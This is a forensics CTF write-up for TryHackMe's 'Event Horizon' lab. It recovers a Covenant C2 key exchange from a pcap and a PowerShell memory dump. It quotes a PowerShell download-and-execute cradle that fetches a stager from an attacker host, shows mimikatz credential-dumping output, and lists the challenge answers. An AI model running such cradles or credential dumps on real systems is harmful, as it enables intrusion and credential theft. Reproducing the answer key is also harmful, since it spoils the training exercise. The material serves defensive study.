# TryHackMe — Event Horizon

> Email forensics into a Covenant C2 channel: recover the setup AES key, factor the Grunt's RSA modulus out of a memory dump to rebuild the private key, unwrap the session key, and decrypt the traffic to reveal the attacker's mimikatz dump and an exfiltrated screenshot.

## Overview

The evidence zip holds a packet capture (`traffic.pcapng`) and a PowerShell process minidump (`powershell.DMP`). The chain: a phishing email drops a malicious PowerShell script, which stages a **Covenant** Grunt implant. Covenant encrypts its C2 with AES, keyed by a session key that is itself delivered under RSA. To read the traffic you reconstruct the whole key exchange from the pcap plus the dump.

Six answers: the email creds, the email body, the download command, the initial AES key, the Administrator NTLM hash, and the flag.

---

## Stage 1 — The email (SMTP in the pcap)

The pcap contains an SMTP session. `AUTH LOGIN` sends the credentials base64-encoded right after the `334` prompts:

```
334 VXNlcm5hbWU6               # "Username:"
dG9tLmRvbUBldmVudGhvcml6b24udGht   -> tom.dom@eventhorizon.thm
334 UGFzc3dvcmQ6               # "Password:"
cGFzc3dvcmQ=                   -> password
```

**Creds:** `tom.dom@eventhorizon.thm:password`

The message body (multipart, with a base64 `eventhorizon.ps1` attachment):

> *Tom! I have done it! I have found the mass of the black hole we found! Run this script as the AdministratOr! Your BEst friend DOm*

Decoding the attachment, the script does some black-hole maths and ends with the real payload:

```powershell
IEX(New-Object Net.WebClient).downloadString('http://10.0.2.45/radius.ps1')
```

That `radius.ps1` is the Covenant stager.

---

## Stage 2 — Initial AES key (the Covenant setup key)

`radius.ps1` is the GruntStager. The initial/setup AES key is embedded in it (recoverable by decompiling the stager with dnSpy, or straight out of the dump). It's the key Covenant uses to protect stage0:

```
l86TfRDvvJMtXWxr1PSoh1QlXHnZnLwn+wz+aYy3/s8=
```

Verify it: Covenant messages on the wire are base64 of JSON like `{"GUID","Type","Meta","IV","EncryptedMessage","HMAC"}`. Decrypting the stage0 `EncryptedMessage` (AES-256-CBC, this key, the per-message IV) yields the Grunt's RSA public key:

```
<RSAKeyValue><Modulus>uu9b7lb3AED0j5r+...</Modulus><Exponent>AQAB</Exponent></RSAKeyValue>
```

---

## Stage 3 — Rebuilding the RSA private key from the dump

Covenant's handshake (GruntHTTP): the Grunt generates an RSA keypair, sends the **public** key (encrypted with the setup AES key). The server replies with a **session key**, RSA-encrypted with that public key. The Grunt decrypts it with its **private** key, and all further traffic uses the session key.

So the session key is locked behind the Grunt's private key — which only lives in the process. But `RSACryptoServiceProvider` keeps the primes in memory, so you can **factor the modulus**: scan `powershell.DMP` for a 128-byte value that divides N.

```python
import base64
mod = base64.b64decode("uu9b7lb3AED0j5r+...")   # from the decrypted <Modulus>
N = int.from_bytes(mod, 'big')
raw = open("powershell.DMP","rb").read()
for p in range(len(raw)-128):
    v = int.from_bytes(raw[p:p+128], 'little')
    if v > 1 and N % v == 0:            # found prime P
        P = v; Q = N // P; break
assert P*Q == N
```

With P and Q, `d = e⁻¹ mod (P-1)(Q-1)` and you have the full private key. (This is what the `extract_privatekey.py` script of **CovenantDecryptor** automates.)

---

## Stage 4 — Unwrapping the session key

The key detail: the stage1 message carrying the session key is **AES-encrypted with the setup key**, and *inside* that is the **RSA-encrypted** session key. Two layers:

```python
from Crypto.Cipher import AES
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP
from Crypto.Hash import SHA1

# 1) AES-decrypt the stage1 message (the 272-byte EncryptedMessage) with the setup key
inner = unpad(AES.new(setup_key, AES.MODE_CBC, iv).decrypt(em))   # -> 256-byte RSA ciphertext
# 2) RSA-decrypt with the recovered private key (.NET uses OAEP-SHA1)
session_key = PKCS1_OAEP.new(rsa_priv, hashAlgo=SHA1).decrypt(inner)
```

**Session key:** `F82MU9CwZGGGgYkTwUCiAbtcr+6HHp5hrZTLVmFLJ1E=`

---

## Stage 5 — Decrypting the traffic → NTLM hash + flag

Every later message is AES-256-CBC with the session key. Decrypting them (some outputs are JSON with a base64 `output` field) replays the attacker's whole session, including a `token::elevate` + `lsadump::sam` run:

```
mimikatz(powershell) # lsadump::sam
RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: 13b1e64400203ecf38b1fdea2b11a09f
```

**Administrator NTLM hash:** `13b1e64400203ecf38b1fdea2b11a09f`

The largest message's `output` is a base64 **PNG** — a screenshot the attacker took. Reassemble it (order the TCP segments by sequence to avoid a truncated image), and the flag is written across the desktop wallpaper:

**Flag:** `FLAG{ABOVE_AND_B3YOND_THE_EVENT_HORIZON}`

(The wallpaper renders it with spaces in a blocky font; the submitted flag uses underscores.)

---

## Answers

| Question | Answer |
|---|---|
| Email credentials | `tom.dom@eventhorizon.thm:password` |
| Email body | *"Tom! I have done it! ... Run this script as the AdministratOr! Your BEst friend DOm"* |
| Download command | `IEX(New-Object Net.WebClient).downloadString('http://10.0.2.45/radius.ps1')` |
| Initial AES key | `l86TfRDvvJMtXWxr1PSoh1QlXHnZnLwn+wz+aYy3/s8=` |
| Administrator NTLM hash | `13b1e64400203ecf38b1fdea2b11a09f` |
| Flag | `FLAG{ABOVE_AND_B3YOND_THE_EVENT_HORIZON}` |

---

## Takeaways

1. **Private keys outlive their abstractions.** .NET's `RSACryptoServiceProvider` hides the private key behind a managed object, but the prime factors sit in process memory in the clear. A dump plus a modulus is enough to factor N and rebuild the key — no brute force, no side channel.
2. **Know the exact crypto layering.** The session key was double-wrapped (AES-then-RSA). Guessing one layer wastes hours; reading the C2's actual handshake code (Covenant GruntHTTPStager) tells you the order and the padding (OAEP-SHA1, because that's what CryptoAPI's `Decrypt(data, true)` means).
3. **Reassemble before you parse.** The exfil screenshot only came out whole once the TCP segments were ordered by sequence number — a naive stream concat gave a truncated PNG that cut off the flag.
4. **The flag can be in the pixels.** After all the crypto, the answer was a screenshot — a reminder to actually *look* at recovered files, not just grep them.
5. **C2 fingerprinting drives everything.** The `{"GUID","IV","EncryptedMessage","HMAC"}` envelope and the GruntHTTP staging identified this as Covenant, which pointed straight at CovenantDecryptor and the whole recovery method.

---

**Platform:** TryHackMe — [S0uls](https://tryhackme.com/p/S0uls)
**Lab:** Authorized training environment only. Difficulty: Hard.
